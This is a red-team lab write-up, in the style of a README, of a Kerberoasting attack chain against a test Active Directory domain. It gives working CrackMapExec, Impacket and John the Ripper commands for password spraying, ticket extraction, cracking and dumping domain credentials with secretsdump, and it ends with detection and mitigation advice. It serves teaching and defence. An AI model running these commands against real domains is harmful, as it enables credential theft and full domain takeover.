# 🔥 Active Directory Attack Lab – Kerberoasting to Domain Compromise

---

## 📌 Overview

This project demonstrates a full Active Directory attack chain from initial access to complete domain compromise using Kerberoasting.

The lab simulates a real-world red team scenario where weak credentials and misconfigured service accounts are exploited.

---

## 🛠️ Lab Setup

### 🖥️ Environment

* Domain Controller: Windows Server 2022
* Domain: corp.local
* Attacker Machine: Kali Linux
* Tools: CrackMapExec, Impacket, John the Ripper

---

### 🌐 Network Configuration

* DC IP: 192.168.10.10
* Kali IP: 192.168.10.30
* Network: Host-Only + NAT

---

### 👤 Domain Configuration

* Users:

  * john (low privilege)
  * svc_account (service account with SPN)

---

### 📸 Setup Screenshots

`Screenshots/Phase-0-Lab-Setup/`

---

## ⚔️ Attack Chain

---

### 🔹 Phase 1: Initial Access (Password Spraying)

Used password spraying to identify valid credentials.

```bash
crackmapexec smb 192.168.10.10 -u users.txt -p Password123 --continue-on-success
```

✅ Valid credentials:

```plaintext
corp.local\john : Password123
```

📸 `Screenshots/Phase-1-Initial-Access/`

---

### 🔹 Phase 2: Enumeration

Enumerated domain users via LDAP.

```bash
impacket-GetADUsers corp.local/john:Password123 -dc-ip 192.168.10.10 -all
```

🔍 Identified:

* svc_account (service account)

📸 `Screenshots/Phase-2-Enumeration/`

---

### 🔹 Phase 3: Kerberoasting

Extracted Kerberos service ticket for service account.

```bash
impacket-GetUserSPNs corp.local/john:Password123 -dc-ip 192.168.10.10 -request
```

💥 Extracted:

```plaintext
$krb5tgs$23$svc_account$...
```

📸 `Screenshots/Phase-3-Kerberoasting/`

---

### 🔹 Phase 4: Password Cracking

Cracked the Kerberos hash offline.

```bash
john --format=krb5tgs hash.txt
```

✅ Result:

```plaintext
svc_account : Service@123
```

📸 `Screenshots/Phase-4-Cracking/`

---

### 🔹 Phase 5: Post-Exploitation

Validated credentials and enumerated access.

```bash
crackmapexec smb 192.168.10.10 -u svc_account -p 'Service@123'
```

📸 `Screenshots/Phase-5-Post-Exploitation/`

---

### 🔹 Phase 6: Privilege Escalation & Domain Compromise

Simulated misconfiguration by granting admin privileges.

```bash
impacket-secretsdump corp.local/svc_account:'Service@123'@192.168.10.10
```

💀 Extracted:

* Administrator hash
* All domain credentials

📸 `Screenshots/Phase-6-Privilege-Escalation/`

---

## 💥 Impact

* Full Active Directory compromise
* Credential exposure for all users
* Potential lateral movement and persistence

---

## 🛡️ Detection & Mitigation

### 🔍 Detection

* Monitor Event ID 4769 (Kerberos TGS requests)
* Detect abnormal spikes in ticket requests
* Identify unusual SPN access patterns

---

### 🛑 Mitigation

* Use Group Managed Service Accounts (gMSA)
* Enforce strong passwords (20+ chars)
* Remove unnecessary SPNs
* Apply least privilege
* Disable RC4 and enforce AES

---

## 🧠 Key Learnings

* Kerberoasting exploits ticketing, not authentication
* Offline cracking avoids lockouts
* Service accounts are high-value targets
* Privilege escalation is often required

---

## 🚀 Future Enhancements

* Pass-the-Hash attacks
* BloodHound attack path analysis
* Golden Ticket attacks
* Persistence techniques

---

## 🧑‍💻 Author

Cybe07
